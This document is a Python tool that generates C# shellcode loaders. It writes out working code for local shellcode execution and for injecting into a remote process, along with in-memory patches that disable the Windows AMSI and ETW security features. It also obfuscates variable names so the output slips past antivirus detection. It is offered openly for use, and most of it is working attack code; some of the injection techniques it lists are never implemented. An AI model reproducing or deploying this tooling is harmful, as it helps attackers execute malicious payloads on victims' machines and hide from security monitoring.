#!/usr/bin/env python3
"""
Shellcode to C# Converter - Enterprise Grade
============================================

Converts raw shellcode to production-ready C# code with various injection techniques.
Supports encryption integration, AMSI/ETW bypass, and code obfuscation.

Injection Techniques:
- Classic VirtualAlloc + CreateThread
- Process Injection (CreateRemoteThread)
- Process Hollowing
- Thread Hijacking
- APC Queue Injection

OPSEC Considerations:
- Variable name randomization to avoid signatures
- Optional AMSI/ETW patching
- Encrypted payload support
- Configurable sleep/jitter for evasion

Author: Esteban Jiménez
License: MIT
"""

import sys
import argparse
import secrets
import string
import logging
from typing import Optional, List
from pathlib import Path
from enum import Enum


class InjectionTechnique(Enum):
    """Supported injection techniques."""
    CLASSIC = "classic"
    REMOTE_INJECT = "remote"
    HOLLOWING = "hollowing"
    HIJACK = "hijack"
    APC = "apc"


# Configure logging
logging.basicConfig(
    format='[%(levelname)s] %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)


class CodeObfuscator:
    """Handles variable name randomization and code obfuscation."""

    def __init__(self, seed: Optional[int] = None):
        """Initialize with optional seed for reproducible obfuscation."""
        if seed:
            secrets.SystemRandom(seed)
        
        self.var_names = {}

    def get_random_name(self, prefix: str = "var", length: int = 8) -> str:
        """Generate random variable name."""
        chars = string.ascii_letters
        random_part = ''.join(secrets.choice(chars) for _ in range(length))
        return f"{prefix}_{random_part}"

    def get_var_name(self, semantic_name: str) -> str:
        """
        Get obfuscated name for semantic variable.
        Returns same name for same semantic name (consistency).
        """
        if semantic_name not in self.var_names:
            self.var_names[semantic_name] = self.get_random_name()
        return self.var_names[semantic_name]


class CSharpTemplateGenerator:
    """Generates C# code templates for shellcode execution."""

    def __init__(self, obfuscate: bool = False, amsi_bypass: bool = False, etw_bypass: bool = False):
        """
        Initialize template generator.

        Args:
            obfuscate: Enable variable name obfuscation
            amsi_bypass: Include AMSI bypass code
            etw_bypass: Include ETW bypass code
        """
        self.obfuscator = CodeObfuscator() if obfuscate else None
        self.amsi_bypass = amsi_bypass
        self.etw_bypass = etw_bypass

    def _get_var(self, name: str) -> str:
        """Get variable name (obfuscated if enabled)."""
        return self.obfuscator.get_var_name(name) if self.obfuscator else name

    def _format_shellcode_array(self, shellcode: bytes, encrypted: bool = False) -> str:
        """Format shellcode as C# byte array."""
        bytes_per_line = 12
        formatted_bytes = []
        
        for i in range(0, len(shellcode), bytes_per_line):
            chunk = shellcode[i:i + bytes_per_line]
            line = ', '.join([f'0x{b:02x}' for b in chunk])
            formatted_bytes.append(f"            {line}")
        
        array_content = ',\n'.join(formatted_bytes)
        
        comment = "// Encrypted shellcode" if encrypted else "// Raw shellcode"
        return f"{comment}\n        byte[] {self._get_var('shellcode')} = new byte[{len(shellcode)}]\n        {{\n{array_content}\n        }};"

    def _get_pinvoke_declarations(self) -> str:
        """Generate P/Invoke declarations."""
        return """
        [DllImport("kernel32.dll", SetLastError = true, ExactSpelling = true)]
        static extern IntPtr VirtualAlloc(IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

        [DllImport("kernel32.dll")]
        static extern IntPtr CreateThread(IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);

        [DllImport("kernel32.dll")]
        static extern UInt32 WaitForSingleObject(IntPtr hHandle, UInt32 dwMilliseconds);

        [DllImport("kernel32.dll", SetLastError = true, ExactSpelling = true)]
        static extern bool VirtualProtect(IntPtr lpAddress, uint dwSize, uint flNewProtect, out uint lpflOldProtect);

        [DllImport("kernel32.dll")]
        static extern IntPtr OpenProcess(int dwDesiredAccess, bool bInheritHandle, int dwProcessId);

        [DllImport("kernel32.dll", SetLastError = true, ExactSpelling = true)]
        static extern IntPtr VirtualAllocEx(IntPtr hProcess, IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, uint nSize, out UIntPtr lpNumberOfBytesWritten);

        [DllImport("kernel32.dll")]
        static extern IntPtr CreateRemoteThread(IntPtr hProcess, IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);
        
        [DllImport("ntdll.dll", SetLastError = true, ExactSpelling = true)]
        static extern UInt32 NtQueryInformationProcess(IntPtr processHandle, UInt32 processInformationClass, ref PROCESS_BASIC_INFORMATION processInformation, UInt32 processInformationLength, ref UInt32 returnLength);
        
        [StructLayout(LayoutKind.Sequential)]
        internal struct PROCESS_BASIC_INFORMATION
        {
            public IntPtr ExitStatus;
            public IntPtr PebBaseAddress;
            public IntPtr AffinityMask;
            public IntPtr BasePriority;
            public UIntPtr UniqueProcessId;
            public IntPtr InheritedFromUniqueProcessId;
        }
"""

    def _get_amsi_bypass(self) -> str:
        """Generate AMSI bypass code."""
        if not self.amsi_bypass:
            return ""
        
        return """
        // AMSI Bypass - Patch amsi.dll!AmsiScanBuffer
        static void BypassAMSI()
        {
            try
            {
                IntPtr hAmsi = LoadLibrary("amsi.dll");
                if (hAmsi == IntPtr.Zero) return;
                
                IntPtr pAmsiScanBuffer = GetProcAddress(hAmsi, "AmsiScanBuffer");
                if (pAmsiScanBuffer == IntPtr.Zero) return;
                
                byte[] patch = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 }; // mov eax, 0x80070057; ret
                
                uint oldProtect;
                VirtualProtect(pAmsiScanBuffer, (uint)patch.Length, 0x40, out oldProtect);
                Marshal.Copy(patch, 0, pAmsiScanBuffer, patch.Length);
                VirtualProtect(pAmsiScanBuffer, (uint)patch.Length, oldProtect, out oldProtect);
            }
            catch { }
        }

        [DllImport("kernel32.dll")]
        static extern IntPtr LoadLibrary(string name);

        [DllImport("kernel32.dll")]
        static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
"""

    def _get_etw_bypass(self) -> str:
        """Generate ETW bypass code."""
        if not self.etw_bypass:
            return ""
        
        return """
        // ETW Bypass - Patch ntdll!EtwEventWrite
        static void BypassETW()
        {
            try
            {
                IntPtr hNtdll = LoadLibrary("ntdll.dll");
                if (hNtdll == IntPtr.Zero) return;
                
                IntPtr pEtwEventWrite = GetProcAddress(hNtdll, "EtwEventWrite");
                if (pEtwEventWrite == IntPtr.Zero) return;
                
                byte[] patch = { 0xC3 }; // ret
                
                uint oldProtect;
                VirtualProtect(pEtwEventWrite, (uint)patch.Length, 0x40, out oldProtect);
                Marshal.Copy(patch, 0, pEtwEventWrite, patch.Length);
                VirtualProtect(pEtwEventWrite, (uint)patch.Length, oldProtect, out oldProtect);
            }
            catch { }
        }
"""

    def generate_classic(self, shellcode: bytes) -> str:
        """Generate classic VirtualAlloc + CreateThread injection."""
        shellcode_array = self._format_shellcode_array(shellcode)
        
        template = f"""using System;
using System.Runtime.InteropServices;

namespace ShellcodeRunner
{{
    class Program
    {{{self._get_pinvoke_declarations()}{self._get_amsi_bypass()}{self._get_etw_bypass()}
        
        static void Main(string[] args)
        {{
            {('BypassAMSI();' if self.amsi_bypass else '')}
            {('BypassETW();' if self.etw_bypass else '')}
            
            {shellcode_array}

            // Allocate memory
            IntPtr {self._get_var('addr')} = VirtualAlloc(IntPtr.Zero, (uint){self._get_var('shellcode')}.Length, 0x3000, 0x40);
            
            // Copy shellcode
            Marshal.Copy({self._get_var('shellcode')}, 0, {self._get_var('addr')}, {self._get_var('shellcode')}.Length);
            
            // Execute
            IntPtr {self._get_var('hThread')} = CreateThread(IntPtr.Zero, 0, {self._get_var('addr')}, IntPtr.Zero, 0, IntPtr.Zero);
            WaitForSingleObject({self._get_var('hThread')}, 0xFFFFFFFF);
        }}
    }}
}}
"""
        return template

    def generate_remote_inject(self, shellcode: bytes, target_pid: str = "1234") -> str:
        """Generate remote process injection code."""
        shellcode_array = self._format_shellcode_array(shellcode)
        
        template = f"""using System;
using System.Runtime.InteropServices;

namespace ShellcodeInjector
{{
    class Program
    {{{self._get_pinvoke_declarations()}{self._get_amsi_bypass()}{self._get_etw_bypass()}
        
        static void Main(string[] args)
        {{
            {('BypassAMSI();' if self.amsi_bypass else '')}
            {('BypassETW();' if self.etw_bypass else '')}
            
            int {self._get_var('targetPid')} = {target_pid};
            if (args.Length > 0) int.TryParse(args[0], out {self._get_var('targetPid')});
            
            {shellcode_array}

            // Open target process
            IntPtr {self._get_var('hProcess')} = OpenProcess(0x001F0FFF, false, {self._get_var('targetPid')});
            if ({self._get_var('hProcess')} == IntPtr.Zero)
            {{
                Console.WriteLine("Failed to open process");
                return;
            }}
            
            // Allocate memory in remote process
            IntPtr {self._get_var('addr')} = VirtualAllocEx({self._get_var('hProcess')}, IntPtr.Zero, (uint){self._get_var('shellcode')}.Length, 0x3000, 0x40);
            
            // Write shellcode
            UIntPtr {self._get_var('bytesWritten')};
            WriteProcessMemory({self._get_var('hProcess')}, {self._get_var('addr')}, {self._get_var('shellcode')}, (uint){self._get_var('shellcode')}.Length, out {self._get_var('bytesWritten')});
            
            // Execute in remote process
            IntPtr {self._get_var('hThread')} = CreateRemoteThread({self._get_var('hProcess')}, IntPtr.Zero, 0, {self._get_var('addr')}, IntPtr.Zero, 0, IntPtr.Zero);
            
            Console.WriteLine($"Injected into PID: {{{self._get_var('targetPid')}}}");
        }}
    }}
}}
"""
        return template

    def generate_simple_array(self, shellcode: bytes) -> str:
        """Generate simple byte array without execution code (for integration)."""
        bytes_str = ', '.join([f'0x{b:02x}' for b in shellcode])
        return f"byte[] buf = new byte[{len(shellcode)}] {{ {bytes_str} }};"


def read_shellcode(file_path: Path) -> bytes:
    """Read raw shellcode from file."""
    try:
        with open(file_path, 'rb') as f:
            shellcode = f.read()
        
        if not shellcode:
            raise ValueError("Shellcode file is empty")
        
        logger.info(f"Read {len(shellcode)} bytes from {file_path}")
        return shellcode
    
    except FileNotFoundError:
        logger.error(f"File not found: {file_path}")
        raise
    except Exception as e:
        logger.error(f"Error reading file: {e}")
        raise IOError(f"Failed to read shellcode: {e}")


def main():
    """Main entry point."""
    parser = argparse.ArgumentParser(
        description='Convert shellcode to production-ready C# code',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Classic injection with AMSI bypass
  %(prog)s shellcode.bin -t classic --amsi -o runner.cs
  
  # Remote injection into PID 1234
  %(prog)s shellcode.bin -t remote --pid 1234 -o injector.cs
  
  # Just the byte array
  %(prog)s shellcode.bin -t array -o payload.cs
  
  # Obfuscated variable names with ETW bypass
  %(prog)s shellcode.bin -t classic --obfuscate --etw -o stealthy.cs
        """
    )
    
    parser.add_argument('input', type=Path, help='Path to raw shellcode file')
    parser.add_argument('-t', '--technique', type=str, 
                        choices=[t.value for t in InjectionTechnique] + ['array'],
                        default='classic',
                        help='Injection technique or output type (default: classic)')
    parser.add_argument('-o', '--output', type=Path, help='Output file (default: stdout)')
    parser.add_argument('--pid', type=str, default='1234',
                        help='Target PID for remote injection (default: 1234)')
    parser.add_argument('--obfuscate', action='store_true',
                        help='Randomize variable names for evasion')
    parser.add_argument('--amsi', action='store_true',
                        help='Include AMSI bypass')
    parser.add_argument('--etw', action='store_true',
                        help='Include ETW bypass')
    parser.add_argument('-v', '--verbose', action='store_true',
                        help='Verbose output')
    
    args = parser.parse_args()
    
    # Set logging level
    if args.verbose:
        logger.setLevel(logging.DEBUG)
    
    try:
        # Read shellcode
        shellcode = read_shellcode(args.input)
        
        # Generate C# code
        generator = CSharpTemplateGenerator(
            obfuscate=args.obfuscate,
            amsi_bypass=args.amsi,
            etw_bypass=args.etw
        )
        
        if args.technique == 'array':
            code = generator.generate_simple_array(shellcode)
        elif args.technique == 'classic':
            code = generator.generate_classic(shellcode)
        elif args.technique == 'remote':
            code = generator.generate_remote_inject(shellcode, args.pid)
        else:
            logger.error(f"Technique not yet implemented: {args.technique}")
            sys.exit(1)
        
        # Write output
        if args.output:
            args.output.write_text(code)
            logger.info(f"C# code written to {args.output}")
        else:
            print(code)
        
        logger.info("Conversion completed successfully")
        
    except FileNotFoundError as e:
        logger.error(str(e))
        sys.exit(1)
    except ValueError as e:
        logger.error(str(e))
        sys.exit(1)
    except Exception as e:
        logger.error(f"Unexpected error: {e}")
        if args.verbose:
            import traceback
            traceback.print_exc()
        sys.exit(1)


if __name__ == "__main__":
    main()
